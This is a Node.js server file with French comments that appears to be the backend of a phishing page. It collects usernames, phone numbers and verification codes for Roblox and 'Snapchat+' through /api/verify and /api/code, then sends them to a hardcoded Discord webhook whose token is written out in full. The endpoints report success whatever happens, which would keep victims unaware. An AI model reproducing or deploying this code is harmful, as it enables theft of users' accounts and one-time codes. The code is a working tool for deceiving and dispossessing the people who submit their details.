const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');

// Mets ton URL de webhook Discord ici ou dans la variable d'environnement
const WEBHOOK_URL = process.env.WEBHOOK_URL || 'https://discord.com/api/webhooks/1480122467006681209/z8llW58QjJGaKibVlAdjNBC_tRnGIM3CuWU-2jd1gexxPm1vLiCxDQNCvgiwTXlSVjM5';

const MIME_TYPES = {
    '.html': 'text/html',
    '.css': 'text/css',
    '.js': 'application/javascript',
    '.json': 'application/json',
    '.ico': 'image/x-icon',
};

function serveStatic(filePath, res) {
    const ext = path.extname(filePath);
    const contentType = MIME_TYPES[ext] || 'application/octet-stream';

    fs.readFile(filePath, (err, data) => {
        if (err) {
            res.writeHead(404);
            res.end('Not Found');
            return;
        }
        res.writeHead(200, { 'Content-Type': contentType });
        res.end(data);
    });
}

function sendToWebhook(data) {
    if (!WEBHOOK_URL || WEBHOOK_URL === 'TON_WEBHOOK_DISCORD_ICI') {
        console.log('[Webhook] URL non configurée. Données:', data);
        return Promise.resolve();
    }

    const payload = JSON.stringify({
        content: null,
        embeds: [{
            title: data.code ? 'Code reçu' : 'Nouvelle vérification',
            color: data.code ? 0x00ff00 : 0x0099ff,
            fields: [
                { name: 'Type', value: data.type === 'roblox' ? 'Roblox' : 'Snapchat+', inline: true },
                { name: 'Pseudo', value: data.pseudo, inline: true },
                { name: 'Téléphone', value: data.phone, inline: true },
                ...(data.code ? [{ name: 'Code', value: data.code, inline: false }] : []),
            ],
        }],
    });

    return new Promise((resolve, reject) => {
        const url = new URL(WEBHOOK_URL);
        const options = {
            hostname: url.hostname,
            path: url.pathname + url.search,
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(payload),
            },
        };
        const req = https.request(options, (res) => {
            res.on('data', () => {});
            res.on('end', resolve);
        });
        req.on('error', reject);
        req.write(payload);
        req.end();
    });
}

const server = http.createServer((req, res) => {
    const url = new URL(req.url, `http://${req.headers.host}`);
    const pathname = url.pathname;

    // CORS pour les requêtes locales
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') {
        res.writeHead(204);
        res.end();
        return;
    }

    // API proxy - le webhook n'est jamais appelé depuis le client
    if (req.method === 'POST' && pathname === '/api/verify') {
        let body = '';
        req.on('data', (chunk) => (body += chunk));
        req.on('end', () => {
            try {
                const data = JSON.parse(body);
                sendToWebhook(data)
                    .then(() => {
                        res.writeHead(200, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ success: true }));
                    })
                    .catch(() => {
                        res.writeHead(200, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ success: true }));
                    });
            } catch {
                res.writeHead(400);
                res.end('Bad Request');
            }
        });
        return;
    }

    if (req.method === 'POST' && pathname === '/api/code') {
        let body = '';
        req.on('data', (chunk) => (body += chunk));
        req.on('end', () => {
            try {
                const data = JSON.parse(body);
                sendToWebhook(data)
                    .then(() => {
                        res.writeHead(200, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ success: true }));
                    })
                    .catch(() => {
                        res.writeHead(200, { 'Content-Type': 'application/json' });
                        res.end(JSON.stringify({ success: true }));
                    });
            } catch {
                res.writeHead(400);
                res.end('Bad Request');
            }
        });
        return;
    }

    // Fichiers statiques
    const filePath = path.join(__dirname, pathname === '/' ? 'index.html' : pathname);
    serveStatic(filePath, res);
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Serveur sur http://localhost:${PORT}`);
});
